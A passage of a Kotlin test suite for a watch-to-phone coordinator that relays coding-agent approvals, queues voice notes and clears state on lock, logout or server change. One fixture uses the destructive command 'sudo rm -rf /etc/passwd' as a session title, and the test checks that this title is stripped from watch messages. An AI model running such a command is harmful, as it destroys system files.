                    sentAtEpochSec = nowSec,
                ),
                nowEpochSec = nowSec,
            )
            assertEquals(WatchApprovalResultStatus.EXPIRED, unknownResp.status)
            assertTrue(noCallTransport.recordedRequests.isEmpty())

            // 2. Signed-out (null cookie)
            val signedOutCoord = WatchPhoneCoordinator(
                transport = noCallTransport,
                cookieProvider = StaticWatchSessionCookieProvider(null),
                lockChecker = StaticHeadlessAppLockChecker(locked = false),
                queueStore = OfflineCaptureQueueStore(File(dir, "q2")),
                serverIdentityProvider = StaticWatchServerIdentityProvider(
                    WatchServerIdentitySnapshot(profiles = listOf(profile)),
                ),
            )
            signedOutCoord.trackApproval(
                WatchTrackedApproval(
                    approvalId = "apr-so",
                    target = ApprovalDecisionTarget.Session(sessionId = "s1", approvalId = "apr-so"),
                    agentKind = WatchAgentKind.CODING,
                    hostLabel = "homesrv",
                    profileId = profile.id,
                    origin = origin,
                    createdAtEpochSec = nowSec,
                ),
                profile = profile,
                nowEpochSec = nowSec,
            )
            val (soResp, soSummary) = signedOutCoord.handleApprovalDecision(
                WatchApprovalDecisionRequest(
                    approvalId = "apr-so",
                    decision = WatchApprovalDecision.ALLOW,
                    nonce = "w-nonce-so-1",
                    sentAtEpochSec = nowSec,
                ),
                nowEpochSec = nowSec,
            )
            assertEquals(WatchApprovalResultStatus.REFUSED_SIGNED_OUT, soResp.status)
            assertEquals(WatchReachability.UNAUTHENTICATED, soSummary.reachability)

            // 3. ServerId mismatch & detaching server URL refuse without HTTP POST
            val mismatchCoord = WatchPhoneCoordinator(
                transport = noCallTransport,
                cookieProvider = StaticWatchSessionCookieProvider("pocketagent_sid=valid"),
                lockChecker = StaticHeadlessAppLockChecker(locked = false),
                queueStore = OfflineCaptureQueueStore(File(dir, "q3")),
                serverIdentityProvider = StaticWatchServerIdentityProvider(
                    WatchServerIdentitySnapshot(
                        profiles = listOf(profile),
                        serverIdsByUrl = mapOf(profile.urlString to "srv-DIFFERENT"),
                    ),
                ),
            )
            mismatchCoord.trackApproval(
                WatchTrackedApproval(
                    approvalId = "apr-mm",
                    target = ApprovalDecisionTarget.Session(sessionId = "s1", approvalId = "apr-mm"),
                    agentKind = WatchAgentKind.CODING,
                    hostLabel = "homesrv",
                    profileId = profile.id,
                    origin = origin,
                    serverId = "srv-ORIGINAL",
                    createdAtEpochSec = nowSec,
                ),
                profile = profile,
                nowEpochSec = nowSec,
            )
            val (mmResp, _) = mismatchCoord.handleApprovalDecision(
                WatchApprovalDecisionRequest(
                    approvalId = "apr-mm",
                    decision = WatchApprovalDecision.ALLOW,
                    nonce = "w-nonce-mm-1",
                    sentAtEpochSec = nowSec,
                ),
                nowEpochSec = nowSec,
            )
            assertEquals(WatchApprovalResultStatus.ERROR, mmResp.status)
            assertTrue(noCallTransport.recordedRequests.isEmpty())

            val detachingCoord = WatchPhoneCoordinator(
                transport = noCallTransport,
                cookieProvider = StaticWatchSessionCookieProvider("pocketagent_sid=valid"),
                lockChecker = StaticHeadlessAppLockChecker(locked = false),
                queueStore = OfflineCaptureQueueStore(File(dir, "q4")),
                serverIdentityProvider = StaticWatchServerIdentityProvider(
                    WatchServerIdentitySnapshot(
                        profiles = listOf(profile),
                        serverIdsByUrl = mapOf(profile.urlString to "srv-1"),
                        detachingServerUrls = setOf(profile.urlString),
                    ),
                ),
            )
            detachingCoord.trackApproval(
                WatchTrackedApproval(
                    approvalId = "apr-detach",
                    target = ApprovalDecisionTarget.Session(sessionId = "s1", approvalId = "apr-detach"),
                    agentKind = WatchAgentKind.CODING,
                    hostLabel = "homesrv",
                    profileId = profile.id,
                    origin = origin,
                    serverId = "srv-1",
                    createdAtEpochSec = nowSec,
                ),
                profile = profile,
                nowEpochSec = nowSec,
            )
            val (detachResp, _) = detachingCoord.handleApprovalDecision(
                WatchApprovalDecisionRequest(
                    approvalId = "apr-detach",
                    decision = WatchApprovalDecision.ALLOW,
                    nonce = "w-nonce-detach-1",
                    sentAtEpochSec = nowSec,
                ),
                nowEpochSec = nowSec,
            )
            assertEquals(WatchApprovalResultStatus.ERROR, detachResp.status)
            assertTrue(noCallTransport.recordedRequests.isEmpty())

            // 4. HTTP 404 (verified server -> already_resolved), 409 (requires_in_app), 401 (signed_out), cross-origin redirect, 502
            data class HttpCase(val status: Int?, val error: Throwable?, val expected: WatchApprovalResultStatus)
            val cases = listOf(
                HttpCase(404, null, WatchApprovalResultStatus.ALREADY_RESOLVED),
                HttpCase(409, null, WatchApprovalResultStatus.REFUSED_REQUIRES_IN_APP),
                HttpCase(401, null, WatchApprovalResultStatus.REFUSED_SIGNED_OUT),
                HttpCase(null, HeadlessClientError.CrossOriginRedirectRefused, WatchApprovalResultStatus.ERROR),
                HttpCase(502, null, WatchApprovalResultStatus.ERROR),
            )
            for ((idx, item) in cases.withIndex()) {
                val t = MockHeadlessTransport(
                    executeHandler = { _, _ ->
                        item.error?.let { throw it }
                        HttpResponse(item.status!!, ByteArray(0))
                    },
                )
                val coord = WatchPhoneCoordinator(
                    transport = t,
                    cookieProvider = StaticWatchSessionCookieProvider("pocketagent_sid=valid"),
                    lockChecker = StaticHeadlessAppLockChecker(locked = false),
                    queueStore = OfflineCaptureQueueStore(File(dir, "q-http-$idx")),
                    serverIdentityProvider = StaticWatchServerIdentityProvider(
                        WatchServerIdentitySnapshot(
                            profiles = listOf(profile),
                            serverIdsByUrl = mapOf(profile.urlString to "srv-1"),
                        ),
                    ),
                )
                val aprId = "apr-http-$idx"
                coord.trackApproval(
                    WatchTrackedApproval(
                        approvalId = aprId,
                        target = ApprovalDecisionTarget.Session(sessionId = "s1", approvalId = aprId),
                        agentKind = WatchAgentKind.CODING,
                        hostLabel = "homesrv",
                        profileId = profile.id,
                        origin = origin,
                        serverId = "srv-1",
                        createdAtEpochSec = nowSec,
                    ),
                    profile = profile,
                    nowEpochSec = nowSec,
                )
                val (resp, _) = coord.handleApprovalDecision(
                    WatchApprovalDecisionRequest(
                        approvalId = aprId,
                        decision = WatchApprovalDecision.ALLOW,
                        nonce = "w-nonce-http-$idx",
                        sentAtEpochSec = nowSec,
                    ),
                    nowEpochSec = nowSec,
                )
                assertEquals("Failed for HTTP case $idx", item.expected, resp.status)
                if (item.error is HeadlessClientError.CrossOriginRedirectRefused) {
                    assertEquals("Blocked cross-origin redirect.", resp.message)
                }
            }
        }
    }

    // ---- 6. Wrist Voice Capture -> OfflineCaptureQueueStore & App Lock Refusal ----

    @Test
    fun voiceCaptureEnqueuesDailyAndInboxAndRefusesWhileLockedOrSignedOut() = runTest {
        withTempDirSuspend { dir ->
            val nowSec = 1_750_000_000L
            val profile = makeProfile(name = "Home Server", url = "https://pa.example.com", kind = ServerKind.STANDALONE)
            val queueStore = OfflineCaptureQueueStore(File(dir, "queue"))
            val lockChecker = MutableLockChecker(initialLocked = false)
            val hintsProvider = HeadlessTargetHintsProvider { profileId ->
                if (profileId == profile.id) {
                    HeadlessTargetHints(
                        vaultsByHostKey = mapOf("" to listOf(CaptureVaultOption(id = "vault-main", name = "Notes"))),
                        lastVaultIdByHostKey = mapOf("" to "vault-main"),
                    )
                } else {
                    null
                }
            }
            val transport = MockHeadlessTransport(executeHandler = { _, _ -> HttpResponse(200, ByteArray(0)) })

            val coordinator = WatchPhoneCoordinator(
                transport = transport,
                cookieProvider = StaticWatchSessionCookieProvider("pocketagent_sid=valid"),
                lockChecker = lockChecker,
                queueStore = queueStore,
                hintsProvider = hintsProvider,
                serverIdentityProvider = StaticWatchServerIdentityProvider(
                    WatchServerIdentitySnapshot(profiles = listOf(profile)),
                ),
            )
            coordinator.handleAuthenticatedChanged(true, profile, nowSec)

            // Daily Note voice capture
            val dailyReq = WatchVoiceCaptureRequest(
                nonce = "w-voice-daily-1",
                destination = WatchCaptureDestination.DAILY_NOTE,
                text = "Remember to benchmark Wear sync \uD83D\uDE80",
                sentAtEpochSec = nowSec,
            )
            val dailyResp = coordinator.handleVoiceCapture(dailyReq, nowEpochSec = nowSec)
            assertEquals(WatchVoiceCaptureResultStatus.QUEUED, dailyResp.status)
            assertEquals(WatchCaptureDestination.DAILY_NOTE, dailyResp.destination)
            assertEquals(1, queueStore.allItems().size)
            val firstItem = queueStore.allItems().first()
            assertEquals(CaptureDestination.DAILY_NOTE, firstItem.destination)
            assertEquals("vault-main", firstItem.vaultId)
            assertEquals("watch-w-voice-daily-1", firstItem.captureId)
            assertEquals("Remember to benchmark Wear sync \uD83D\uDE80", firstItem.text)

            // Duplicate nonce returns deduplicated without adding a duplicate item
            val dupResp = coordinator.handleVoiceCapture(dailyReq, nowEpochSec = nowSec + 2L)
            assertEquals(WatchVoiceCaptureResultStatus.DEDUPLICATED, dupResp.status)
            assertEquals(1, queueStore.allItems().size)

            // Inbox voice capture
            val inboxReq = WatchVoiceCaptureRequest(
                nonce = "w-voice-inbox-1",
                destination = WatchCaptureDestination.INBOX_NOTE,
                text = "Idea for Phase 5",
                sentAtEpochSec = nowSec,
            )
            val inboxResp = coordinator.handleVoiceCapture(inboxReq, nowEpochSec = nowSec)
            assertEquals(WatchVoiceCaptureResultStatus.QUEUED, inboxResp.status)
            assertEquals(2, queueStore.allItems().size)
            assertEquals(CaptureDestination.INBOX_NOTE, queueStore.allItems().last().destination)

            // Expired voice note rejected
            val expiredResp = coordinator.handleVoiceCapture(
                WatchVoiceCaptureRequest(
                    nonce = "w-voice-expired-1",
                    destination = WatchCaptureDestination.DAILY_NOTE,
                    text = "Too old",
                    sentAtEpochSec = nowSec - 305L,
                ),
                nowEpochSec = nowSec,
            )
            assertEquals(WatchVoiceCaptureResultStatus.INVALID, expiredResp.status)
            assertEquals(2, queueStore.allItems().size)

            // Refuse while App Lock is locked — queue must remain untouched!
            lockChecker.setLocked(true)
            val lockedResp = coordinator.handleVoiceCapture(
                WatchVoiceCaptureRequest(
                    nonce = "w-voice-locked-1",
                    destination = WatchCaptureDestination.DAILY_NOTE,
                    text = "Should not be queued while locked",
                    sentAtEpochSec = nowSec,
                ),
                nowEpochSec = nowSec,
            )
            assertEquals(WatchVoiceCaptureResultStatus.REFUSED_LOCKED, lockedResp.status)
            assertEquals(2, queueStore.allItems().size)
        }
    }

    // ---- 7. Live Hub Refresh, Wipe Transitions, Defer-or-Resync & WatchCompanionState ----

    @Test
    fun refreshFromServerHubAndWipePathsAndDeferOrResync() = runTest {
        withTempDirSuspend { dir ->
            val nowSec = 1_750_000_000L
            val hubProfile = makeProfile(name = "Family Hub", url = "https://hub.example.com", kind = ServerKind.HUB)
            val secondProfile = makeProfile(name = "Work Box", url = "https://work.example.com", kind = ServerKind.STANDALONE)

            val hubSummaryJson = """
            {
              "totals": {
                "needYou": 2,
                "running": 3,
                "unread": 1,
                "idle": 0,
                "queued": 0,
                "byKind": {
                  "coding": { "needYou": 1, "running": 2, "unread": 0, "idle": 0 },
                  "pocket": { "needYou": 1, "running": 1, "unread": 1 }
                }
              },
              "hosts": [
                {
                  "hostId": "h-alpha",
                  "label": "Alpha Box",
                  "online": true,
                  "platform": "linux",
                  "status": "ok",
                  "fetchedAt": 1750000000000,
                  "summary": {
                    "needYou": 2,
                    "running": 3,
                    "unread": 1,
                    "idle": 0,
                    "queued": 0,
                    "byKind": {
                      "coding": { "needYou": 1, "running": 2, "unread": 0, "idle": 0 },
                      "pocket": { "needYou": 1, "running": 1, "unread": 1 }
                    },
                    "computedAt": 1750000000000
                  }
                }
              ],
              "computedAt": 1750000000000
            }
            """.trimIndent()

            // Server responses include sensitive titles/commands to verify they are strictly discarded.
            val sessionsJson = """
            {
              "sessions": [
                {
                  "id": "sess-alpha-1",
                  "title": "SECRET sudo rm -rf /etc/passwd",
                  "pendingApprovalsCount": 1,
                  "pendingApprovalId": "apr-hub-code-1"
                }
              ]
            }
            """.trimIndent()
            val chatsJson = """
            {
              "chats": [
                {
                  "id": "chat-alpha-1",
                  "title": "Private Financial Plan",
                  "awaitingApproval": true,
                  "pendingApprovalId": "apr-hub-pocket-1"
                }
              ]
            }
            """.trimIndent()

            val transport = MockHeadlessTransport(
                executeHandler = { req, _ ->
                    when (pathOf(req.url)) {
                        "/api/hub/agents/summary" -> HttpResponse(200, hubSummaryJson.toByteArray(Charsets.UTF_8))
                        "/h/h-alpha/api/sessions" -> HttpResponse(200, sessionsJson.toByteArray(Charsets.UTF_8))
                        "/h/h-alpha/api/planner/chats" -> HttpResponse(200, chatsJson.toByteArray(Charsets.UTF_8))
                        else -> {
                            fail("Unexpected path ${req.url}")
                            HttpResponse(404, ByteArray(0))
                        }
                    }
                },
            )

            val lockChecker = MutableLockChecker(initialLocked = false)
            val coordinator = WatchPhoneCoordinator(
                transport = transport,
                cookieProvider = StaticWatchSessionCookieProvider("pocketagent_hub_sid=valid"),
                lockChecker = lockChecker,
                queueStore = OfflineCaptureQueueStore(File(dir, "queue")),
                serverIdentityProvider = StaticWatchServerIdentityProvider(
                    WatchServerIdentitySnapshot(
                        profiles = listOf(hubProfile, secondProfile),
                        serverIdsByUrl = mapOf(hubProfile.urlString to "hub-srv-1"),
                    ),
                ),
            )

            val synced = coordinator.refreshFromServer(profile = hubProfile, nowEpochSec = nowSec)
            assertEquals(WatchReachability.ONLINE, synced.reachability)
            assertEquals(2, synced.pendingApprovalsCount)
            assertEquals(3, synced.runningAgentsCount)
            assertEquals(2, synced.pendingApprovals.size)

            // Verify zero sensitive titles/commands/sessionIds/chatIds made it into wire JSON
            val wireJson = WatchMessageCodec.encodeToJson(WatchWireMessage.SummarySync(synced))
            assertFalse(wireJson.contains("SECRET"))
            assertFalse(wireJson.contains("rm -rf"))
            assertFalse(wireJson.contains("Financial"))
            assertFalse(wireJson.contains("sess-alpha-1"))
            assertFalse(wireJson.contains("chat-alpha-1"))

            // Defer-or-resync: stays pending until markSummaryPushed, and re-checks lock before resync!
            assertTrue(coordinator.needsSummaryPush())
            lockChecker.setLocked(true)
            val resyncWhileLocked = coordinator.summaryForResync(nowSec)
            assertEquals(WatchReachability.LOCKED, resyncWhileLocked.reachability)
            assertEquals("PocketAgent", resyncWhileLocked.serverLabel)
            assertTrue(resyncWhileLocked.pendingApprovals.isEmpty())
            assertEquals(0, resyncWhileLocked.pendingApprovalsCount)
            lockChecker.setLocked(false)

            // Re-populate and verify wipe on logout
            coordinator.refreshFromServer(profile = hubProfile, nowEpochSec = nowSec)
            coordinator.markSummaryPushed()
            assertFalse(coordinator.needsSummaryPush())

            val afterLogout = coordinator.handleAuthenticatedChanged(false, hubProfile, nowSec)
            assertEquals(WatchReachability.UNAUTHENTICATED, afterLogout.reachability)
            assertTrue(afterLogout.pendingApprovals.isEmpty())
            assertEquals(0, afterLogout.pendingApprovalsCount)
            assertTrue(coordinator.currentTrackedApprovalIds().isEmpty())

            // Wipe on server switch
            coordinator.refreshFromServer(profile = hubProfile, nowEpochSec = nowSec)
            val afterSwitch = coordinator.handleServerSwitched(toProfile = secondProfile, nowEpochSec = nowSec)
            assertEquals("Work Box", afterSwitch.serverLabel)
            assertEquals(WatchReachability.OFFLINE, afterSwitch.reachability)
            assertTrue(afterSwitch.pendingApprovals.isEmpty())
            assertTrue(coordinator.currentTrackedApprovalIds().isEmpty())

            // Wipe on server deletion (last server removed -> unconfigured)
            coordinator.refreshFromServer(profile = hubProfile, nowEpochSec = nowSec)
            val afterDelete = coordinator.handleServerDeleted(
                deletedProfile = hubProfile,
                remainingActiveProfile = null,
                nowEpochSec = nowSec,
            )
            assertEquals(WatchReachability.UNCONFIGURED, afterDelete.reachability)
            assertEquals("PocketAgent", afterDelete.serverLabel)
            assertTrue(afterDelete.pendingApprovals.isEmpty())
            assertTrue(coordinator.currentTrackedApprovalIds().isEmpty())
        }
    }

    @Test
    fun watchCompanionStateClearsCardsOnLockSignOutAndResolution() {
        val nowSec = 1_750_000_000L
        val card = WatchPendingApprovalCard.sanitized(
            approvalId = "apr-1",
            agentKind = WatchAgentKind.CODING,
            hostLabel = "homesrv",
            createdAtEpochSec = nowSec,
        )
        var state = WatchCompanionState().applySummary(
            WatchSummaryPayload.create(
                reachability = WatchReachability.ONLINE,
                serverLabel = "Home",
                pendingApprovalsCount = 1,
                runningAgentsCount = 2,
                pendingApprovals = listOf(card),
                updatedAtEpochSec = nowSec,
            ),
        )
        assertEquals(1, state.summary.pendingApprovals.size)

        state = state.markApprovalInFlight("apr-1")
        assertTrue("apr-1" in state.inFlightApprovalIds)

        state = state.applyApprovalResponse(
            WatchApprovalDecisionResponse.create(
                approvalId = "apr-1",
                nonce = "w-nonce-1",
                status = WatchApprovalResultStatus.RESOLVED,
                message = "Allowed.",
            ),
            nowEpochSec = nowSec,
        )
        assertFalse("apr-1" in state.inFlightApprovalIds)
        assertTrue(state.summary.pendingApprovals.isEmpty())
        assertEquals(0, state.summary.pendingApprovalsCount)

        // Refused locked clears everything to locked neutral state
        state = state.applySummary(
            WatchSummaryPayload.create(
                reachability = WatchReachability.ONLINE,
                serverLabel = "Home",
                pendingApprovalsCount = 1,
                runningAgentsCount = 1,
                pendingApprovals = listOf(card),
                updatedAtEpochSec = nowSec,
            ),
        )
        state = state.applyApprovalResponse(
            WatchApprovalDecisionResponse.create(
                approvalId = "apr-1",
                nonce = "w-nonce-2",
                status = WatchApprovalResultStatus.REFUSED_LOCKED,
                message = "Unlock PocketAgent on phone.",
            ),
            nowEpochSec = nowSec,
        )
        assertEquals(WatchReachability.LOCKED, state.summary.reachability)
        assertEquals("PocketAgent", state.summary.serverLabel)
        assertTrue(state.summary.pendingApprovals.isEmpty())
        assertTrue(state.inFlightApprovalIds.isEmpty())
    }

    // ---- 8. Nonce Replay Tracker Bounds & Retention ----

    @Test
    fun nonceReplayTrackerEnforcesRetentionAndMaxEntries() {
        val tracker = WatchNonceReplayTracker(maxEntries = 3, retentionSeconds = 60L)
        assertTrue(tracker.acceptIfFresh("w-nonce-0001", nowEpochSec = 100L))
        assertFalse(tracker.acceptIfFresh("w-nonce-0001", nowEpochSec = 120L))
        assertTrue(tracker.contains("w-nonce-0001", nowEpochSec = 160L))
        assertFalse(tracker.contains("w-nonce-0001", nowEpochSec = 161L))

        assertTrue(tracker.acceptIfFresh("w-nonce-0002", nowEpochSec = 110L))
        assertTrue(tracker.acceptIfFresh("w-nonce-0003", nowEpochSec = 120L))
        assertTrue(tracker.acceptIfFresh("w-nonce-0004", nowEpochSec = 130L))
        // Capacity 3 evicted oldest (w-nonce-0001)
        assertEquals(3, tracker.size)
        assertFalse(tracker.contains("w-nonce-0001", nowEpochSec = 130L))
        assertTrue(tracker.contains("w-nonce-0004", nowEpochSec = 130L))
    }

    // ---- 9. Concurrency / Reentrancy Barrier Tests (Zero Sleeps) ----

    @Test
    fun refreshAbandonedWhenLockedDuringSuspendedTransportAndRecoversOnUnlock() = runTest {
        withTempDirSuspend { dir ->
            val nowSec = 1_750_000_000L
            val profile = makeProfile(name = "Secret Server", url = "https://pa.example.com", kind = ServerKind.STANDALONE)

            val summaryJson = """
            {
              "needYou": 2,
              "running": 3,
              "unread": 0,
              "idle": 0,
              "queued": 0,
              "byKind": {
                "coding": { "needYou": 1, "running": 2, "unread": 0, "idle": 0 },
                "pocket": { "needYou": 1, "running": 1, "unread": 0 }
              },
              "computedAt": 1750000000000
            }
            """.trimIndent()
            val sessionsJson = """{"sessions":[{"id":"sess-1","pendingApprovalsCount":1,"pendingApprovalId":"apr-stale-1"}]}"""
            val chatsJson = """{"chats":[{"id":"chat-1","awaitingApproval":true,"pendingApprovalId":"apr-stale-2"}]}"""

            val sessionsGate = AsyncBarrierGate()
            var gateEnabled = true
            val transport = MockHeadlessTransport(
                executeHandler = { req, _ ->
                    val path = pathOf(req.url)
                    if (path == "/api/sessions" && gateEnabled) {
                        sessionsGate.arriveAndWaitForRelease()
                    }
                    when (path) {
                        "/api/agents/summary" -> HttpResponse(200, summaryJson.toByteArray(Charsets.UTF_8))
                        "/api/sessions" -> HttpResponse(200, sessionsJson.toByteArray(Charsets.UTF_8))
                        "/api/planner/chats" -> HttpResponse(200, chatsJson.toByteArray(Charsets.UTF_8))
                        else -> HttpResponse(404, ByteArray(0))
                    }
                },
            )

            val lockChecker = MutableLockChecker(initialLocked = false)
            val coordinator = WatchPhoneCoordinator(
                transport = transport,
                cookieProvider = StaticWatchSessionCookieProvider("pocketagent_sid=valid"),
                lockChecker = lockChecker,
                queueStore = OfflineCaptureQueueStore(File(dir, "queue")),
                serverIdentityProvider = StaticWatchServerIdentityProvider(
                    WatchServerIdentitySnapshot(
                        profiles = listOf(profile),
                        serverIdsByUrl = mapOf(profile.urlString to "srv-1"),
                    ),
                ),
            )

            val refreshDeferred = async {
                coordinator.refreshFromServerOutcome(profile = profile, nowEpochSec = nowSec)
            }
            sessionsGate.waitUntilArrived()

            // Engage App Lock mid-flight while /api/sessions is suspended!
            lockChecker.setLocked(true)
            val lockedSummary = coordinator.handleAppLockChanged(
                isLocked = true,
                activeProfile = profile,
                nowEpochSec = nowSec + 1L,
            )
            assertEquals(WatchReachability.LOCKED, lockedSummary.reachability)
            assertEquals("PocketAgent", lockedSummary.serverLabel)
            assertTrue(lockedSummary.pendingApprovals.isEmpty())
            assertTrue(coordinator.needsSummaryPush())

            sessionsGate.release()
            val outcome = refreshDeferred.await()

            assertTrue(outcome.wasAbandoned)
            assertEquals(WatchReachability.LOCKED, outcome.summary.reachability)
            val latest = coordinator.currentLatestSummary()
            assertEquals(WatchReachability.LOCKED, latest.reachability)
            assertEquals("PocketAgent", latest.serverLabel)
            assertEquals(0, latest.pendingApprovalsCount)
            assertTrue(latest.pendingApprovals.isEmpty())
            assertTrue(coordinator.currentTrackedApprovalIds().isEmpty())
            assertFalse(transport.recordedRequests.any { pathOf(it.url) == "/api/planner/chats" })

            // Unlocking later allows a fresh refresh to succeed cleanly
            gateEnabled = false
            lockChecker.setLocked(false)
            coordinator.handleAppLockChanged(isLocked = false, activeProfile = profile, nowEpochSec = nowSec + 5L)
            val freshOutcome = coordinator.refreshFromServerOutcome(profile = profile, nowEpochSec = nowSec + 6L)
            assertFalse(freshOutcome.wasAbandoned)
            assertEquals(WatchReachability.ONLINE, freshOutcome.summary.reachability)
            assertEquals(2, freshOutcome.summary.pendingApprovalsCount)
            assertEquals(setOf("apr-stale-1", "apr-stale-2"), coordinator.currentTrackedApprovalIds())
        }
    }

    @Test
    fun refreshAbandonedOnLogoutServerSwitchAndServerDeleteDuringSuspendedTransport() = runTest {
        withTempDirSuspend { dir ->
            val nowSec = 1_750_000_000L
            val profileA = makeProfile(name = "Server A", url = "https://a.example.com", kind = ServerKind.STANDALONE)
            val profileB = makeProfile(name = "Server B", url = "https://b.example.com", kind = ServerKind.STANDALONE)

            val summaryJson = """{"needYou":1,"running":2,"unread":0,"idle":0,"queued":0,"byKind":{"coding":{"needYou":1,"running":2,"unread":0,"idle":0},"pocket":{"needYou":0,"running":0,"unread":0}},"computedAt":1750000000000}"""
            val sessionsJson = """{"sessions":[{"id":"sess-a","pendingApprovalsCount":1,"pendingApprovalId":"apr-a-1"}]}"""

            // 1. Logout during suspended /api/agents/summary
            run {
                val gate = AsyncBarrierGate()
                val transport = MockHeadlessTransport(
                    executeHandler = { req, _ ->
                        if (pathOf(req.url) == "/api/agents/summary") {
                            gate.arriveAndWaitForRelease()
                            HttpResponse(200, summaryJson.toByteArray(Charsets.UTF_8))
                        } else {
                            HttpResponse(200, sessionsJson.toByteArray(Charsets.UTF_8))
                        }
                    },
                )
                val coord = WatchPhoneCoordinator(
                    transport = transport,
                    cookieProvider = StaticWatchSessionCookieProvider("pocketagent_sid=valid"),
                    lockChecker = StaticHeadlessAppLockChecker(locked = false),
                    queueStore = OfflineCaptureQueueStore(File(dir, "q-logout")),
                    serverIdentityProvider = StaticWatchServerIdentityProvider(
                        WatchServerIdentitySnapshot(profiles = listOf(profileA, profileB)),
                    ),
                )
                val task = async { coord.refreshFromServerOutcome(profile = profileA, nowEpochSec = nowSec) }
                gate.waitUntilArrived()
                coord.handleAuthenticatedChanged(false, profileA, nowSec)
                gate.release()
                val outcome = task.await()

                assertTrue(outcome.wasAbandoned)
                assertEquals(WatchReachability.UNAUTHENTICATED, coord.currentLatestSummary().reachability)
                assertTrue(coord.currentTrackedApprovalIds().isEmpty())
                assertFalse(transport.recordedRequests.any { pathOf(it.url) == "/api/sessions" })
            }

            // 2. Server switch (A -> B) during suspended /api/agents/summary
            run {
                val gate = AsyncBarrierGate()
                val transport = MockHeadlessTransport(
                    executeHandler = { req, _ ->
                        if (pathOf(req.url) == "/api/agents/summary") {
                            gate.arriveAndWaitForRelease()
                            HttpResponse(200, summaryJson.toByteArray(Charsets.UTF_8))
                        } else {
                            HttpResponse(200, sessionsJson.toByteArray(Charsets.UTF_8))
                        }
                    },
                )
                val coord = WatchPhoneCoordinator(
                    transport = transport,
                    cookieProvider = StaticWatchSessionCookieProvider("pocketagent_sid=valid"),
                    lockChecker = StaticHeadlessAppLockChecker(locked = false),
                    queueStore = OfflineCaptureQueueStore(File(dir, "q-switch")),
                    serverIdentityProvider = StaticWatchServerIdentityProvider(
                        WatchServerIdentitySnapshot(profiles = listOf(profileA, profileB)),
                    ),
                )
                val task = async { coord.refreshFromServerOutcome(profile = profileA, nowEpochSec = nowSec) }
                gate.waitUntilArrived()
                coord.handleServerSwitched(toProfile = profileB, nowEpochSec = nowSec)
                gate.release()
                val outcome = task.await()

                assertTrue(outcome.wasAbandoned)
                assertEquals("Server B", coord.currentLatestSummary().serverLabel)
                assertEquals(WatchReachability.OFFLINE, coord.currentLatestSummary().reachability)
                assertTrue(coord.currentTrackedApprovalIds().isEmpty())
            }

            // 3. Server deletion during suspended /api/agents/summary
            run {
                val gate = AsyncBarrierGate()
                val transport = MockHeadlessTransport(
                    executeHandler = { req, _ ->
                        if (pathOf(req.url) == "/api/agents/summary") {
                            gate.arriveAndWaitForRelease()
                            HttpResponse(200, summaryJson.toByteArray(Charsets.UTF_8))
                        } else {
                            HttpResponse(200, sessionsJson.toByteArray(Charsets.UTF_8))
                        }
                    },
                )
                val coord = WatchPhoneCoordinator(
                    transport = transport,
                    cookieProvider = StaticWatchSessionCookieProvider("pocketagent_sid=valid"),
                    lockChecker = StaticHeadlessAppLockChecker(locked = false),
                    queueStore = OfflineCaptureQueueStore(File(dir, "q-delete")),
                    serverIdentityProvider = StaticWatchServerIdentityProvider(
                        WatchServerIdentitySnapshot(profiles = listOf(profileA)),
                    ),
                )
                val task = async { coord.refreshFromServerOutcome(profile = profileA, nowEpochSec = nowSec) }
                gate.waitUntilArrived()
                coord.handleServerDeleted(profileA, remainingActiveProfile = null, nowEpochSec = nowSec)
                gate.release()
                val outcome = task.await()

                assertTrue(outcome.wasAbandoned)
                assertEquals(WatchReachability.UNCONFIGURED, coord.currentLatestSummary().reachability)
                assertEquals("PocketAgent", coord.currentLatestSummary().serverLabel)
                assertTrue(coord.currentTrackedApprovalIds().isEmpty())
            }
        }
    }

    @Test
    fun approvalDecisionBlocksPostAndPreservesNonceWhenLockedDuringCookieOrIdentityAwaits() = runTest {
        withTempDirSuspend { dir ->
            val nowSec = 1_750_000_000L
            val profile = makeProfile(name = "Home Server", url = "https://pa.example.com", kind = ServerKind.STANDALONE)
            val origin = profile.origin!!

            val tracked = WatchTrackedApproval(
                approvalId = "apr-race-1",
                target = ApprovalDecisionTarget.Session(sessionId = "sess-1", approvalId = "apr-race-1"),
                agentKind = WatchAgentKind.CODING,
                hostLabel = "Home Server",
                profileId = profile.id,
                origin = origin,
                serverId = "srv-1",
                createdAtEpochSec = nowSec,
            )

            // Subcase A: Lock engages during cookieProvider suspension
            run {
                val cookieGate = AsyncBarrierGate()
                val lockChecker = MutableLockChecker(initialLocked = false)
                val transport = MockHeadlessTransport(
                    executeHandler = { _, _ ->
                        fail("POST must NOT be sent when lock engaged during cookie await")
                        HttpResponse(200, ByteArray(0))
                    },
                )
                val coord = WatchPhoneCoordinator(
                    transport = transport,
                    cookieProvider = WatchSessionCookieProvider {
                        cookieGate.arriveAndWaitForRelease()
                        "pocketagent_sid=valid"
                    },
                    lockChecker = lockChecker,
                    queueStore = OfflineCaptureQueueStore(File(dir, "q-cookie-race")),
                    serverIdentityProvider = StaticWatchServerIdentityProvider(
                        WatchServerIdentitySnapshot(
                            profiles = listOf(profile),
                            serverIdsByUrl = mapOf(profile.urlString to "srv-1"),
                        ),
                    ),
                )
                coord.trackApproval(tracked, profile, nowSec)

                val req = WatchApprovalDecisionRequest(
                    approvalId = "apr-race-1",
                    decision = WatchApprovalDecision.ALLOW,
                    nonce = "w-nonce-cookie-race",
                    sentAtEpochSec = nowSec,
                )
                val task = async { coord.handleApprovalDecision(req, nowEpochSec = nowSec) }
                cookieGate.waitUntilArrived()

                lockChecker.setLocked(true)
                coord.handleAppLockChanged(isLocked = true, activeProfile = profile, nowEpochSec = nowSec)
                cookieGate.release()

                val (resp, summary) = task.await()
                assertEquals(WatchApprovalResultStatus.REFUSED_LOCKED, resp.status)
                assertEquals(WatchReachability.LOCKED, summary.reachability)
                assertTrue(transport.recordedRequests.isEmpty())
                assertFalse("Nonce must not be consumed when aborted before POST", coord.isNonceRecorded("w-nonce-cookie-race", nowSec))
            }

            // Subcase B: Lock engages during serverIdentityProvider suspension; unlock + retry with same nonce succeeds!
            run {
                val identityGate = AsyncBarrierGate()
                var gateEnabled = true
                val lockChecker = MutableLockChecker(initialLocked = false)
                val transport = MockHeadlessTransport(
                    executeHandler = { req, _ ->
                        assertEquals("POST", req.method)
                        assertEquals("/api/sessions/sess-1/permissions/apr-race-1", pathOf(req.url))
                        HttpResponse(200, """{"ok":true}""".toByteArray(Charsets.UTF_8))
                    },
                )
                val coord = WatchPhoneCoordinator(
                    transport = transport,
                    cookieProvider = StaticWatchSessionCookieProvider("pocketagent_sid=valid"),
                    lockChecker = lockChecker,
